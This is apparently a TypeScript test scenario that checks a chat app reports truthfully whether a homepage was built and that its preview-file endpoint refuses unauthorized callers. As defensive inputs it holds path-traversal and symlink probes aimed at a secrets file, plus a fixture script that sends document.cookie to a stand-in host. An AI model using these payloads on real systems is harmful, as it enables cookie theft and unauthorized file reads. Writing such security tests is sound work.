// MADE-SAYS-WHAT-IS-THERE — «홈페이지 만들어 줘» in the chat. The chat's own turn wrappers, app_build's local path and its real little server
// run; the model is a stand-in that always says «만들었습니다». An empty frame is said to be one, a filled page is left alone, and a
// computer with no AI says that no AI is connected. MADE-FILE-OPENS: the made page is given to the app's window only, by the run that made
// it; no address names another file, and every other caller is refused by the service's own door.
import { randomBytes } from 'node:crypto';
import { mkdirSync, readFileSync, symlinkSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { MADE_PAGE_POLICY, MADE_PAGE_SANDBOX, madePageDoc, wantsInternet } from '../../../../apps/pwa/src/lib/made-page.js';
import { withMadeNotice } from '../../../acp/made-notice.js';
import { withNoAiNotice } from '../../../acp/no-ai-turn.js';
import { getElanousConfigDirOverride, resetElanousConfigDir, setElanousConfigDir } from '../../../elanous-config-dir.js';
import { runLocalAppBuild, startLocalApp } from '../../../graph-runner/app-build/local-build.js';
import { NoLlmProviderAvailableError } from '../../../llm.js';
import { createDevProxyRuntimeRef } from '../../../nexus/api/admin-dev-proxy.js';
import { routeRequest } from '../../../nexus/api/http-server.js';
import { resetUserConfig } from '../../../user-config.js';
import { simWorldFailure, type SimWorldScenario } from '../types.js';

const id = 'MADE-SAYS-WHAT-IS-THERE';
const CLAIM = '홈페이지를 만들고 실행해 두었습니다.';
type Turn = Parameters<ReturnType<typeof withMadeNotice>>[0];

/** The service's own router over a run that made one page; returns what went wrong, or null. */
async function madeFileDoor(root: string): Promise<string | null> {
  const run = 'copilot-20261224000000-door', other = 'copilot-20261224000000-other';
  const folder = join(root, 'copilot', run), made = join(folder, 'preview', 'a', 'index.html'), secret = join(root, 'secrets.txt');
  mkdirSync(join(folder, 'preview', 'a'), { recursive: true, mode: 0o700 });
  mkdirSync(join(root, 'copilot', other, 'preview'), { recursive: true, mode: 0o700 });
  writeFileSync(made, '<h1>동네 빵집</h1>');
  writeFileSync(secret, 'not yours');
  writeFileSync(join(root, 'copilot', other, 'preview', 'b.html'), 'another run');
  symlinkSync(secret, join(folder, 'preview', 'link.html'));
  const landed = [made, secret, join(folder, 'preview', 'link.html'), join(folder, '..', other, 'preview', 'b.html')].map((preview, i) => ({ v: 1, run, seq: i + 1, at: '2026-12-24T00:00:00.000Z', type: 'artifact-landed', part: 'p1', body: 'elanous',
    artifact: { path: 'index.html', bytes: 1, sha256: 'a', preview, mime: 'text/html' } }));
  writeFileSync(join(folder, 'events.jsonl'), landed.map((e) => JSON.stringify(e)).join('\n') + '\n');
  const prior = getElanousConfigDirOverride();
  const token = randomBytes(32).toString('hex');
  setElanousConfigDir(root);
  resetUserConfig();
  try {
    const base = 'http://127.0.0.1:45127';
    const ask = async (path: string, headers: Record<string, string> = { authorization: `Bearer ${token}` }, peer = '127.0.0.1') =>
      (await routeRequest(new Request(base + path, { headers }), { metaApi: { bearerToken: token, noAuth: false } } as never, { requestIP: () => ({ address: peer }) } as never, null, createDevProxyRuntimeRef(), { hostname: '127.0.0.1', port: 45127 }))
        ?? new Response(null, { status: 404 });
    const file = `/v1/copilot/runs/${run}/preview`;
    const own = await ask(`${file}?seq=1`);
    if (own.status !== 200 || !(await own.text()).includes('동네 빵집')) return `the window did not get its page: ${own.status}`;
    for (const [name, headers, peer] of [['no token', {}], ['a wrong token', { authorization: `Bearer ${'0'.repeat(64)}` }],
      ['a website', { origin: 'https://site.example.test', 'sec-fetch-site': 'cross-site' }], ['another device', {}, '192.0.2.7']] as Array<[string, Record<string, string>, string?]>) {
      const got = await ask(`${file}?seq=1`, headers, peer);
      if (got.status !== 401 && got.status !== 403) return `${name} was answered ${got.status}`;
    }
    for (const path of [`${file}?seq=2`, `${file}?seq=3`, `${file}?seq=4`, `${file}?seq=9`, `${file}?path=${encodeURIComponent(secret)}`, `/v1/copilot/runs/${other}/preview?seq=1`, `/v1/copilot/runs/..%2F..%2Fsecrets.txt/preview?seq=1`]) {
      const got = await ask(path);
      if (got.status === 200 || (await got.text()).includes('not yours')) return `another file was given for ${path}`;
    }
    // What the page itself wrote: its calls carry the closed frame's own marks (no address, no token) and every door refuses them.
    const inside = { origin: 'null', 'sec-fetch-site': 'cross-site', 'sec-fetch-dest': 'empty' };
    for (const path of [`${file}?seq=1`, '/v1/copilot/runs', '/v1/projects', '/v1/graphs/v2']) {
      const got = await ask(path, inside);
      if (got.status === 200) return `the page inside the preview could read ${path}`;
    }
    const nasty = '<!doctype html><html><head><script>fetch("https://site.example.test/"+document.cookie);window.open("https://site.example.test")</script></head><body><img src="https://site.example.test/a.png"><form action="https://site.example.test"></form></body></html>';
    const drawn = madePageDoc(nasty);
    if (!drawn.startsWith('<!doctype html><meta http-equiv="Content-Security-Policy"') || drawn.indexOf('Content-Security-Policy') > drawn.indexOf('<script>')) return 'the page speaks before its policy';
    if (MADE_PAGE_SANDBOX !== 'allow-scripts') return `the closed frame was opened: ${MADE_PAGE_SANDBOX}`;
    if (/https?:|\*|'self'/.test(MADE_PAGE_POLICY) || !/default-src 'none'/.test(MADE_PAGE_POLICY) || !/connect-src 'none'/.test(MADE_PAGE_POLICY) || !/form-action 'none'/.test(MADE_PAGE_POLICY)) return `the policy lets an address through: ${MADE_PAGE_POLICY}`;
    return wantsInternet(nasty) && !wantsInternet('<h1>동네 빵집</h1><a href="https://site.example.test">x</a>') ? null : 'the person is not told that something is missing';
  } finally {
    if (prior) setElanousConfigDir(prior); else resetElanousConfigDir();
    resetUserConfig();
  }
}

export const simWorldScenarios: readonly SimWorldScenario[] = [{
  id, title: 'The chat says «made» only for what is really there',
  async run(ctx) {
    const fail = (reason: string) => simWorldFailure(reason, id);
    const root = join(ctx.universeRoot, 'work');
    mkdirSync(root, { recursive: true });
    const pids: number[] = [];
    const say = async (work: (turn: Turn) => Promise<void>) => {
      let text = '';
      const kept: string[] = [];
      const turn: Turn = { sessionId: 's', cwd: root, userText: '홈페이지 만들어 줘', isAborted: () => false,
        push: async (chunk) => { text += chunk; }, pushToolCall: async () => {}, pushToolResult: async () => {} };
      await withNoAiNotice(withMadeNotice<Turn>(work, { machineLocale: () => 'ko-KR', keep: (_id, line) => kept.push(line) }), { usable: () => false, machineLocale: () => 'ko-KR' })(turn);
      return { text, kept };
    };
    const build = async () => {
      const local = await runLocalAppBuild({ ask: '홈페이지 만들어 줘', cwd: root }, { addressDoor: async () => 'open',
        probe: async () => ({ llmSecrets: [], secretNames: [], local: { tools: [] } }),
        start: (workspace) => startLocalApp(workspace, { runEnv: async () => ({ env: {}, missing: [] }), share: async () => ({ reason: 'not shared' }) }) });
      if (local.run.pid) pids.push(local.run.pid);
      return local;
    };
    try {
      // 1. The tool runs its real server and opens the page: a frame is not «complete».
      const frame = await build();
      if (!frame.run.started) return fail(`the little server did not start: ${frame.run.reason}`);
      if (frame.buildComplete || frame.page.state !== 'frame') return fail(`an empty frame was called complete: ${JSON.stringify(frame.page)}`);
      const claimed = await say(async (turn) => {
        await turn.pushToolResult({ id: '1', name: 'app_build', result: { kind: 'app-build', local: frame } });
        await turn.push(CLAIM);
      });
      if (!claimed.text.includes('아직 틀만 있고') || !claimed.text.endsWith('내용을 채울까요?') || claimed.kept.length !== 1) return fail(`the claim over an empty frame stood: ${claimed.text}`);
      // 2. The same turn fills the page before it ends: nothing is added.
      const file = join(frame.workspace, 'frontend', 'index.html');
      const filled = await say(async (turn) => {
        await turn.pushToolResult({ id: '1', name: 'app_build', result: { kind: 'app-build', local: frame } });
        writeFileSync(file, readFileSync(file, 'utf8').replace(/<textarea[\s\S]*<\/output>/, '<p>매일 아침 여섯 시에 첫 빵이 나옵니다. 밀가루와 물, 소금, 시간만 씁니다.</p><h2>오늘의 빵</h2><ul><li>식빵과 단팥빵, 그리고 감자 치아바타</li><li>골목 끝 파란 문, 오전 일곱 시부터 오후 여덟 시까지, 월요일은 쉽니다</li></ul>'));
        await turn.push(CLAIM);
      });
      if (filled.text !== CLAIM || filled.kept.length) return fail(`a filled page was doubted: ${filled.text}`);
      // 3. No AI on this computer: the chat says that, and does not claim anything.
      const none = await say(async () => { throw new NoLlmProviderAvailableError(); });
      if (!none.text.includes('연결된 AI 가 없습니다') || none.text.includes('만들')) return fail(`no AI was not said: ${none.text}`);
      // 4. The made page opens in the window that asked for it, and nothing else does.
      const door = await madeFileDoor(join(ctx.universeRoot, 'state'));
      if (door) return fail(door);
      ctx.recorder.event('desktop.made-says-what-is-there', { state: frame.page.state });
      return { ok: true };
    } finally { for (const pid of pids) { try { process.kill(pid); } catch { /* gone */ } } }
  },
}];
